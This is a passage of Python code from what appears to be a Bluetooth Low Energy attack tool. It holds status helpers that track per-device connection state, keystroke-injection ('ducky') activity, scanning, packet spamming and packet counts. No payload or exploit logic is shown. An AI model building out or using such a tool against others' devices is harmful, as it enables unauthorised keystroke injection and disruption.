        _conn_state[mac]['ducky_active'] = False
    return {'status': 'stopped'}

def get_conn_status(mac: str) -> dict:
    if mac in _conn_state:
        return _conn_state[mac]
    return {'status': 'IDLE', 'log': [], 'ducky_log': [], 'progress': 0, 'pin_req': False}

def get_devices():
    import badble_engine as _badble
    badble_st = _badble.get_state()
    badble_target = (badble_st.get('target_addr') or '').upper()
    badble_conn = badble_st.get('connected', False)
    badble_connecting = badble_st.get('connecting', False)
    devs = list(_state['devices'])
    for d in devs:
        mac = d.get('mac', '').upper()
        cs = _conn_state.get(mac, {})
        if mac and mac == badble_target:
            if badble_conn:
                d['conn_status'] = 'CONNECTED'
            elif badble_connecting:
                d['conn_status'] = 'CONNECTING'
            else:
                d['conn_status'] = cs.get('status', 'IDLE') if cs else 'IDLE'
        else:
            d['conn_status'] = cs.get('status', 'IDLE') if cs else 'IDLE'
        d['ducky_active'] = bool(cs.get('ducky_active', False))
    return devs

def get_state():
    return _state

def is_scanning():
    return _state['scanning']

def is_spamming():
    return _state['spamming']

def packets_sent():
    return _state['packets_sent']
